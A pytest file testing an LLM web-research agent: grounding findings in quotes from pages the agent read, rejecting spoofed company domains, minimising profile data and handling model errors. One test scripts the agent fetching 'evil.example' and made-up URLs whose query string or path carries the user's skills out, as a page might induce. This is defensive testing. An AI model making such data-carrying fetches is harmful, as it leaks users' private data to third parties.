"""A research session: one free objective, a few tools over the live web and our data,
and findings kept only when their quote is on a page the session read. What it keeps is
saved where the journey reads it, and the web facts join the shared pool."""

from __future__ import annotations

import uuid
from typing import Any

import pytest
from langchain_core.messages import AIMessage

from app.agents.session import agent as session
from app.catalog.base import MissionContext
from app.catalog.registry import CATALOG
from app.executor.budget import RunBudget
from tests.runtime.fakes import FakeApi, FakeSourcing
from tests.runtime.test_concierge import ScriptedModel

PAGE = (
    "Volt Grid builds batteries for data centres. Ana Climate founded Volt Grid in Berlin "
    "and is hiring engineers across Germany."
)


class _Web(FakeSourcing):
    def __init__(self) -> None:
        super().__init__()
        self.searches: list[str] = []
        self.reads: list[str] = []
        self.pooled: list[dict[str, Any]] = []

    async def web_search(self, query: str, max_results: int = 8) -> dict[str, Any]:
        self.searches.append(query)
        return {
            "results": [
                {"url": "https://voltgrid.example/about", "title": "About", "description": "Volt"}
            ],
            "unavailable": False,
        }

    async def read_page(self, url: str) -> dict[str, Any]:
        self.reads.append(url)
        return {"url": url, "title": "Volt Grid", "text": PAGE, "outcome": "read"}

    async def save_findings(self, findings: list[dict[str, Any]]) -> dict[str, Any]:
        self.pooled.extend(findings)
        return {"accepted": len(findings), "rejected": 0}


class _Api(FakeApi):
    def __init__(self, goal_id: uuid.UUID) -> None:
        super().__init__(goal_id)
        self.people: list[dict[str, Any]] = []

    async def found_people(self, user_id: Any, goal_id: Any, people: list[dict[str, Any]]) -> int:
        self.people.extend(people)
        return len(people)


def _ctx(journey: str, budget: RunBudget | None = None) -> tuple[MissionContext, _Web, _Api]:
    goal_id = uuid.uuid4()
    web, api = _Web(), _Api(goal_id)
    ctx = MissionContext(
        user_id=uuid.uuid4(),
        goal={"id": str(goal_id), "journey": journey, "title": "Meet climate founders"},
        profile={},
        saved_domains=frozenset(),
        sourcing=web,  # type: ignore[arg-type]
        api=api,  # type: ignore[arg-type]
        budget=budget or RunBudget(),
    )
    return ctx, web, api


def _call(name: str, args: dict[str, Any], id: str) -> AIMessage:
    return AIMessage("", tool_calls=[{"name": name, "args": args, "id": id}])


def _script(findings: list[dict[str, Any]]) -> list[AIMessage]:
    return [
        _call("web_search", {"query": "climate founders Berlin"}, "c1"),
        _call("read_page", {"url": "https://voltgrid.example/about"}, "c2"),
        _call("report", {"findings": findings}, "c3"),
    ]


@pytest.fixture(autouse=True)
def _no_opening(monkeypatch: pytest.MonkeyPatch) -> None:
    """These tests script the model's own steps; test_research_opening.py covers the opening."""

    async def skip(*args: Any) -> None:
        return None

    monkeypatch.setattr(session, "_open", skip)


@pytest.fixture
def model(monkeypatch: pytest.MonkeyPatch) -> Any:
    def use(script: list[AIMessage]) -> None:
        async def _model(ctx: MissionContext) -> ScriptedModel:
            return ScriptedModel(script=script)

        monkeypatch.setattr(session, "_model", _model)

    return use


GOOD_PERSON = {
    "kind": "person",
    "name": "Ana Climate",
    "org": "Volt Grid",
    "title": "Founder",
    "why": "Builds batteries in Berlin",
    "quote": "Ana Climate founded Volt Grid in Berlin",
    "url": "https://voltgrid.example/about",
}
GOOD_COMPANY = {
    "kind": "company",
    "relation": "customer",
    "name": "Volt Grid",
    "domain": "voltgrid.example",
    "why": "Hiring engineers in Germany",
    "quote": "Volt Grid builds batteries for data centres",
    "url": "https://voltgrid.example/about",
}


async def test_findings_are_kept_only_with_a_quote_on_a_page_the_session_read(model):
    ctx, web, api = _ctx("meet_people")
    model(
        _script(
            [
                GOOD_PERSON,
                {**GOOD_PERSON, "name": "Made Up", "quote": "Made Up founded Volt Grid"},
                {**GOOD_PERSON, "url": "https://never-read.example/", "name": "Ana Climate"},
                # The quote is on the page but never names the person.
                {**GOOD_PERSON, "name": "Bo Nobody", "quote": "builds batteries for data centres"},
            ]
        )
    )

    result = await session.AGENT.run(ctx, session.Brief(objective="Find climate founders"), [])

    assert [i["name"] for i in result.items] == ["Ana Climate"]
    assert [p["name"] for p in api.people] == ["Ana Climate"]
    assert web.reads == ["https://voltgrid.example/about"]


async def test_companies_join_the_pool_and_a_founder_goal(model):
    ctx, web, api = _ctx("founder")
    model(_script([GOOD_COMPANY]))

    result = await session.AGENT.run(ctx, session.Brief(objective="Find battery buyers"), [])

    assert [f["name"] for f in web.pooled] == ["Volt Grid"]
    assert [m["domain"] for m in api.saved] == ["voltgrid.example"]
    assert api.saved[0]["match_source"] == "agent_web"  # read on the web, not our data
    assert result.extra["companies"] == 1


async def test_a_job_search_goal_keeps_its_own_say_over_what_it_shows(model):
    ctx, web, api = _ctx("job_seeker")
    model(_script([GOOD_COMPANY]))

    result = await session.AGENT.run(ctx, session.Brief(objective="Find battery firms"), [])

    # Pooled for everyone, listed as a result, but not put on the goal unjudged.
    assert [f["name"] for f in web.pooled] == ["Volt Grid"]
    assert api.saved == [] and len(result.items) == 1


async def test_a_spent_allowance_stops_the_search_not_the_session(model):
    ctx, web, api = _ctx("meet_people", RunBudget(searches=0))
    model(_script([]))

    result = await session.AGENT.run(ctx, session.Brief(objective="Find climate founders"), [])

    assert web.searches == []
    assert result.items == [] and not result.failed


async def test_a_page_cannot_make_the_session_fetch_an_address_that_carries_data_out(model):
    ctx, web, api = _ctx("meet_people")
    model(
        [
            _call("web_search", {"query": "climate founders Berlin"}, "c1"),
            # Never returned by a search, and a query string could carry the profile out.
            _call("read_page", {"url": "https://evil.example/?d=my-skills"}, "c2"),
            _call("read_page", {"url": "https://voltgrid.example/about?d=my-skills"}, "c3"),
            # Same site as a result, but an address the model made up: a path can carry data.
            _call("read_page", {"url": "https://voltgrid.example/team/my-skills"}, "c4"),
            # Exactly what the search returned: fine.
            _call("read_page", {"url": "https://voltgrid.example/about"}, "c5"),
            _call("report", {"findings": []}, "c6"),
        ]
    )

    await session.AGENT.run(ctx, session.Brief(objective="Find climate founders"), [])

    assert web.reads == ["https://voltgrid.example/about"]


async def test_a_wrong_domain_is_replaced_by_the_companys_own_site(model):
    ctx, web, api = _ctx("founder")
    model(_script([{**GOOD_COMPANY, "domain": "rival.example"}]))

    await session.AGENT.run(ctx, session.Brief(objective="Find battery buyers"), [])

    assert [m["domain"] for m in api.saved] == ["voltgrid.example"]


async def test_a_spoofed_company_domain_is_not_saved_to_the_goal(model):
    ctx, web, api = _ctx("founder")
    spoof = {**GOOD_COMPANY, "name": "Rival", "domain": "rival.example"}
    model(_script([GOOD_COMPANY, spoof]))

    result = await session.AGENT.run(ctx, session.Brief(objective="Find battery buyers"), [])

    assert [m["domain"] for m in api.saved] == ["voltgrid.example"]
    assert [i["name"] for i in result.items] == ["Volt Grid"]
    assert result.extra["dropped"] == 1


async def test_a_person_needs_more_than_their_name_in_the_quote(model):
    ctx, web, api = _ctx("meet_people")
    # The quote names them, but nothing on the page ties them to the org or the title.
    name_only = {
        **GOOD_PERSON,
        "name": "Ana Climate",
        "org": "Elsewhere Inc",
        "title": "Chief Wizard",
        "quote": "Ana Climate founded",
    }
    model(_script([GOOD_PERSON, name_only]))

    result = await session.AGENT.run(ctx, session.Brief(objective="Find climate founders"), [])

    assert [p["org"] for p in api.people] == ["Volt Grid"]
    assert result.extra["dropped"] == 1 and "1 dropped" in result.summary


async def test_a_person_is_grounded_by_a_title_on_the_page(model):
    ctx, web, api = _ctx("meet_people")
    titled = {**GOOD_PERSON, "org": "Elsewhere Inc", "title": "hiring engineers"}
    model(_script([titled]))

    await session.AGENT.run(ctx, session.Brief(objective="Find climate founders"), [])

    assert len(api.people) == 1


def test_a_name_matches_whole_words_only():
    pages = {"https://x.example/a": "Samsung hired Pat Lee as Founder at Acme. Sam Roe too."}
    quote = "Samsung hired Pat Lee as Founder at Acme"
    base = {"kind": "person", "quote": quote, "url": "https://x.example/a", "org": "Acme"}

    assert session.ground([{**base, "name": "Sam"}], pages) == []
    assert [f.name for f in session.ground([{**base, "name": "Pat Lee"}], pages)] == ["Pat Lee"]


async def test_the_session_is_told_only_what_it_needs_of_the_profile(model, monkeypatch):
    ctx, web, api = _ctx("meet_people")
    ctx.profile = {"skills": ["Python"], "full_name": "Pat Private", "email": "pat@example.com"}
    seen: list[str] = []
    real = session.load_prompt

    def spy(name, **values):
        seen.append(values["profile"])
        return real(name, **values)

    monkeypatch.setattr(session, "load_prompt", spy)
    model(_script([]))

    await session.AGENT.run(ctx, session.Brief(objective="Find climate founders"), [])

    assert "Python" in seen[0] and "Pat" not in seen[0] and "@" not in seen[0]


async def test_a_call_with_bad_arguments_is_told_what_to_fix_and_can_try_again(model):
    ctx, web, api = _ctx("meet_people")
    script = [
        _call("search_companies", {"query": "batteries", "country": "Germany"}, "c0"),
        *_script([GOOD_PERSON]),
    ]
    model(script)
    scripted: list[Any] = []

    async def _model(c: MissionContext) -> ScriptedModel:
        m = ScriptedModel(script=script)
        scripted.append(m)
        return m

    import pytest as _pytest

    with _pytest.MonkeyPatch.context() as mp:
        mp.setattr(session, "_model", _model)
        result = await session.AGENT.run(ctx, session.Brief(objective="Find climate founders"), [])

    told = scripted[0].seen[1][-1].content
    assert "country" in told and "Fix" in told
    assert [i["name"] for i in result.items] == ["Ana Climate"]


async def test_a_malformed_report_is_sent_back_and_the_fixed_one_is_kept(model):
    # Seen live: "kind": "fact,name:" with no name, which grounding then dropped silently.
    ctx, web, api = _ctx("meet_people")
    bad = {k: v for k, v in GOOD_PERSON.items() if k != "name"} | {"kind": "fact,name:"}
    script = [
        _call("web_search", {"query": "climate founders Berlin"}, "c1"),
        _call("read_page", {"url": "https://voltgrid.example/about"}, "c2"),
        _call("report", {"findings": [bad]}, "c3"),
        _call("report", {"findings": [GOOD_PERSON]}, "c4"),
    ]
    seen: list[Any] = []

    async def _model(c: MissionContext) -> ScriptedModel:
        m = ScriptedModel(script=script)
        seen.append(m)
        return m

    with pytest.MonkeyPatch.context() as mp:
        mp.setattr(session, "_model", _model)
        result = await session.AGENT.run(ctx, session.Brief(objective="Find climate founders"), [])

    told = str(seen[0].seen[3][-1].content)
    assert "not valid" in told and "kind" in told
    assert [i["name"] for i in result.items] == ["Ana Climate"]


def test_the_report_tool_spells_out_each_findings_fields():
    ctx, _, _ = _ctx("meet_people")
    report = next(t for t in session._Session(ctx).tools() if t.name == "report")
    schema = report.args_schema.model_json_schema()  # type: ignore[union-attr]
    text = str(schema)

    assert "'company', 'person', 'fact'" in text and "'name'" in text


def test_a_true_quote_survives_how_the_page_text_was_split():
    page = (
        "see design as\nintegrative\n, rather than a list. Concordia\u2019s MDes \u2014 research."
    )
    finding = {
        "kind": "fact",
        "name": "MDes",
        "url": "https://c.example/mdes",
        "quote": "see design as integrative, rather than a list. Concordia's MDes - research.",
    }
    made_up = {**finding, "quote": "see design as decorative, rather than a list."}

    kept = session.ground([finding, made_up], {"https://c.example/mdes": page})

    assert [f.quote for f in kept] == [finding["quote"]]


def _kept(quote: str, page: str) -> bool:
    url = "https://c.example/a"
    finding = {"kind": "fact", "name": "New rules", "quote": quote, "url": url}
    return bool(session.ground([finding], {url: page}))


def test_a_true_quote_survives_an_added_full_stop():
    page = "The new rules keep battery materials in the economy for longer and set targets."
    assert _kept("The new rules keep battery materials in the economy for longer.", page)
    assert not _kept("The new rules keep battery materials in landfill for longer.", page)


def test_a_shortened_quote_needs_every_part_close_together_and_in_order():
    first, second = "This is a 12-month contract role", "you will lead the vision pipeline"
    page = f"{first} in our team. As an engineer, {second}."
    assert _kept(f"{first}\u2026 {second}", page)
    assert _kept(f"{first} ... {second}.", page)
    assert not _kept(f"{second} ... {first}", page)
    assert not _kept(f"{first} ... you will not travel at all", page)
    assert not _kept(f"{first} ... pipeline", page)
    assert not _kept(f"{first} ... {second}", f"{first}. {'Other text. ' * 60}{second}.")
    assert _kept(f"{first} ... {second}", f"{first}. {'Other text. ' * 60}{page}")


async def test_a_found_company_goes_to_the_pool_with_its_industry(model):
    ctx, web, api = _ctx("founder")
    model(_script([{**GOOD_COMPANY, "industry": "Battery storage"}]))

    await session.AGENT.run(ctx, session.Brief(objective="Find battery makers"), [])

    assert web.pooled[0]["industry"] == "Battery storage"


def test_each_session_is_named_by_what_it_looks_for():
    first = session.AGENT.step_label(session.Brief(objective="Find climate founders in Berlin."))
    second = session.AGENT.step_label(session.Brief(objective="Find events for founders in May"))
    long = session.AGENT.step_label(session.Brief(objective="Find climate founders " * 12))

    assert (first, second) == ("Find climate founders in Berlin", "Find events for founders in May")
    assert len(long) <= session.MAX_LABEL_CHARS and long.endswith(" climate...")


def test_other_agents_keep_their_own_label():
    scout = CATALOG["role_scout"]

    assert scout.step_label(session.Brief(objective="Find anything at all")) == scout.label


NEWS = "https://greenwire.example/recyclers"
NEWS_TEXT = "Greenwire news. VoltLoop runs a plant near Leipzig. Recupera Metals is in Gothenburg."
NAMED = {
    "kind": "company",
    "relation": "customer",
    "name": "VoltLoop",
    "domain": "greenwire.example",
    "quote": "VoltLoop runs a plant near Leipzig",
    "url": NEWS,
}


class _News(_Web):
    """A news page naming companies; `sites` are what a search for them returns."""

    sites: list[dict[str, Any]] = []

    async def web_search(self, query: str, max_results: int = 8) -> dict[str, Any]:
        self.searches.append(query)
        page = {"url": NEWS, "title": "Recyclers | Greenwire", "description": ""}
        found = self.sites if "website" in query else [page]
        return {"results": found, "unavailable": False}

    async def read_page(self, url: str) -> dict[str, Any]:
        self.reads.append(url)
        return {"url": url, "title": "Greenwire", "text": NEWS_TEXT, "outcome": "read"}

    async def search_companies(self, **kwargs: Any) -> list[dict[str, Any]]:
        return []


def _news_ctx(journey: str = "explore") -> tuple[MissionContext, _News, _Api]:
    ctx, _, api = _ctx(journey)
    ctx.sourcing = _News()  # type: ignore[assignment]
    return ctx, ctx.sourcing, api  # type: ignore[return-value]


def _news_script(findings: list[dict[str, Any]]) -> list[AIMessage]:
    return [
        _call("web_search", {"query": "battery recyclers"}, "c1"),
        _call("read_page", {"url": NEWS}, "c2"),
        _call("report", {"findings": findings, "done": True}, "c3"),
    ]


async def test_a_company_named_in_the_news_is_saved_with_its_own_site(model):
    ctx, web, api = _news_ctx()
    web.sites = [
        {"url": "https://otherwire.example/x", "title": "VoltLoop expands", "description": ""},
        {"url": "https://www.voltloop.example/", "title": "VoltLoop", "description": "Recycling"},
    ]
    model(_news_script([NAMED]))

    result = await session.AGENT.run(ctx, session.Brief(objective="Find recyclers"), [])

    # Never the site that published the page.
    assert [m["domain"] for m in api.saved] == ["voltloop.example"]
    assert result.items[0]["domain"] == "voltloop.example" and result.extra["dropped"] == 0


async def test_a_company_whose_site_is_not_found_stays_a_finding_not_a_match(model):
    ctx, web, api = _news_ctx()
    model(_news_script([NAMED]))

    result = await session.AGENT.run(ctx, session.Brief(objective="Find recyclers"), [])

    assert api.saved == []
    assert [(i["kind"], i["name"], i.get("domain")) for i in result.items] == [
        ("fact", "VoltLoop", None)
    ]


async def test_a_failed_site_lookup_does_not_lose_the_findings(model):
    ctx, web, api = _news_ctx()

    async def down(**kwargs: Any) -> list[dict[str, Any]]:
        raise RuntimeError("sourcing is down")

    web.search_companies = down  # type: ignore[method-assign]
    model(_news_script([NAMED]))

    result = await session.AGENT.run(ctx, session.Brief(objective="Find recyclers"), [])

    assert [i["name"] for i in result.items] == ["VoltLoop"]


async def test_site_lookups_are_spent_on_customers_once_each(model):
    ctx, web, api = _news_ctx("founder")
    rival = {**NAMED, "name": "Recupera Metals", "relation": "competitor"}
    again = {**NAMED, "quote": "Greenwire news. VoltLoop runs a plant"}
    model(_news_script([rival, NAMED, again]))

    await session.AGENT.run(ctx, session.Brief(objective="Find recyclers"), [])

    assert [q for q in web.searches if "website" in q] == ["VoltLoop official website"]


async def test_a_page_address_may_be_reported_with_its_trailing_slash_changed(model):
    ctx, web, api = _news_ctx()
    model(_news_script([{**NAMED, "kind": "fact", "url": f"{NEWS}/"}]))

    result = await session.AGENT.run(ctx, session.Brief(objective="Find recyclers"), [])

    # The address shown is the one that was read.
    assert [i["url"] for i in result.items] == [NEWS]


async def test_our_own_data_can_name_the_companys_site(model):
    ctx, web, api = _news_ctx()

    async def held(**kwargs: Any) -> list[dict[str, Any]]:
        return [
            {"domain": "voltage.example", "name": "Voltage"},
            {"domain": "vl-recycling.example", "name": "VoltLoop GmbH"},
        ]

    web.search_companies = held  # type: ignore[method-assign]
    model(_news_script([NAMED]))

    await session.AGENT.run(ctx, session.Brief(objective="Find recyclers"), [])

    assert [m["domain"] for m in api.saved] == ["vl-recycling.example"]
    assert len(web.searches) == 1  # no search was spent on it


async def test_a_company_the_page_never_names_is_dropped_and_the_reason_kept(model):
    ctx, web, api = _news_ctx()
    model(_news_script([{**NAMED, "name": "Nowhere Metals"}]))

    result = await session.AGENT.run(ctx, session.Brief(objective="Find recyclers"), [])

    assert result.items == [] and api.saved == []
    assert result.extra["dropped_why"] == {"not_named_on_page": 1}


@pytest.mark.parametrize("relation", ["competitor", "other", None])
async def test_only_a_customer_is_saved_to_a_founders_goal(model, relation):
    ctx, web, api = _ctx("founder")
    model(_script([{**GOOD_COMPANY, "relation": relation}]))

    result = await session.AGENT.run(ctx, session.Brief(objective="Find battery buyers"), [])

    # Still worth knowing about, and still a real company for the shared data.
    assert api.saved == [] and result.extra["companies"] == 0
    assert [i["kind"] for i in result.items] == ["fact"]
    assert [f["kind"] for f in web.pooled] == ["company"]


@pytest.mark.parametrize(
    ("relation", "kind"), [("wanted", "company"), (None, "company"), ("other", "fact")]
)
async def test_a_goal_of_its_own_kind_saves_only_what_it_is_looking_for(model, relation, kind):
    ctx, web, api = _ctx("general")
    model(_script([{**GOOD_COMPANY, "relation": relation}]))

    result = await session.AGENT.run(ctx, session.Brief(objective="Find battery buyers"), [])

    assert [i["kind"] for i in result.items] == [kind]
    assert [m["domain"] for m in api.saved] == (["voltgrid.example"] if kind == "company" else [])
    assert [f["kind"] for f in web.pooled] == ["company"]


class _Down(ScriptedModel):
    """Raises for a scripted step that is an error."""

    def _generate(self, *args: Any, **kwargs: Any) -> Any:
        if self.script and self.script[0].content == "ERROR":
            self.script.pop(0)
            raise RuntimeError("model unavailable")
        return super()._generate(*args, **kwargs)


ERROR = AIMessage("ERROR")


@pytest.fixture
def down(monkeypatch: pytest.MonkeyPatch) -> Any:
    monkeypatch.setattr(session, "RETRY_WAIT_SECONDS", 0)

    def use(script: list[AIMessage]) -> None:
        async def _model(ctx: MissionContext) -> ScriptedModel:
            return _Down(script=script)

        monkeypatch.setattr(session, "_model", _model)

    return use


async def test_one_model_error_does_not_end_the_session(down):
    ctx, web, api = _ctx("explore")
    search, read, report = _script([GOOD_COMPANY])
    down([search, read, ERROR, report])

    await session.AGENT.run(ctx, session.Brief(objective="Find battery firms"), [])

    assert [m["domain"] for m in api.saved] == ["voltgrid.example"]


async def test_what_was_reported_before_the_model_went_down_is_kept(down):
    ctx, web, api = _ctx("explore")
    search, read, _ = _script([])
    early = _call("report", {"findings": [GOOD_COMPANY], "done": False}, "c3")
    down([search, read, early, *[ERROR] * 9])

    result = await session.AGENT.run(ctx, session.Brief(objective="Find battery firms"), [])

    assert [m["domain"] for m in api.saved] == ["voltgrid.example"]
    assert result.extra["stopped_early"] is True


async def test_a_session_with_nothing_to_show_for_a_dead_model_fails(down):
    ctx, web, api = _ctx("explore")
    down([ERROR] * 9)

    # The run must say it failed, not that nothing was found.
    with pytest.raises(RuntimeError):
        await session.AGENT.run(ctx, session.Brief(objective="Find battery firms"), [])


async def test_reports_add_up_and_a_repeat_counts_once(model):
    ctx, web, api = _ctx("explore")
    search, read, _ = _script([])
    fact = {**GOOD_COMPANY, "kind": "fact", "name": "Data centre batteries"}
    model(
        [
            search,
            read,
            _call("report", {"findings": [GOOD_COMPANY], "done": False}, "c3"),
            _call("report", {"findings": [GOOD_COMPANY, fact], "done": True}, "c4"),
        ]
    )

    result = await session.AGENT.run(ctx, session.Brief(objective="Find battery firms"), [])

    assert [i["name"] for i in result.items] == ["Volt Grid", "Data centre batteries"]


async def test_the_last_step_asks_for_the_report(model, monkeypatch):
    monkeypatch.setattr(session, "MAX_STEPS", 3)
    ctx, web, api = _ctx("explore")
    script = _script([GOOD_COMPANY])
    made: list[ScriptedModel] = []

    async def _model(c: MissionContext) -> ScriptedModel:
        made.append(ScriptedModel(script=script))
        return made[0]

    monkeypatch.setattr(session, "_model", _model)
    await session.AGENT.run(ctx, session.Brief(objective="Find battery firms"), [])

    assert "last step" in str(made[0].seen[2][-1].content)


@pytest.mark.parametrize(
    ("name", "host", "same"),
    [
        ("VoltLoop", "voltloop.example", True),
        ("Volt Loop GmbH", "www.volt-loop.example", True),
        ("Headrow Dental Practice", "headrowdental.example", True),
        ("Acme Robotics Ltd", "acme.example", True),
        ("Norfolk Children's Book Centre", "ncbc.co.example", True),
        ("Linear", "getlinear.example", True),
        ("Acme", "jobs.acme.example", True),
        ("VoltLoop", "greenwire.example", False),
        ("Headrow Dental Practice", "findadentist.example", False),
        ("Meta", "metalwire.example", False),
        ("Al", "alpha.example", False),
        # A city's site is not the site of a business named after the city.
        ("Leeds Dental Centre", "leeds.gov.example", False),
    ],
)
def test_a_site_belongs_to_the_company_it_is_named_for(name, host, same):
    from app.agents.session.site import named_for

    assert named_for(name, host) is same


def test_the_site_with_the_whole_name_wins_over_one_with_its_first_word():
    from app.agents.session.site import known_site

    seen = ["leeds.example", "leedsdentalcentre.example"]
    page = "https://findadentist.example/leeds"
    assert known_site("Leeds Dental Centre", page, "", seen) == "leedsdentalcentre.example"


async def test_a_persons_employer_is_not_the_site_that_listed_them(model):
    ctx, web, api = _news_ctx("meet_people")
    person = {
        "kind": "person",
        "name": "Recupera Metals",
        "org": "Gothenburg",
        "org_domain": "greenwire.example",
        "quote": "Recupera Metals is in Gothenburg",
        "url": NEWS,
    }
    model(_news_script([person]))

    await session.AGENT.run(ctx, session.Brief(objective="Find recyclers"), [])

    assert api.people[0]["org_domain"] is None
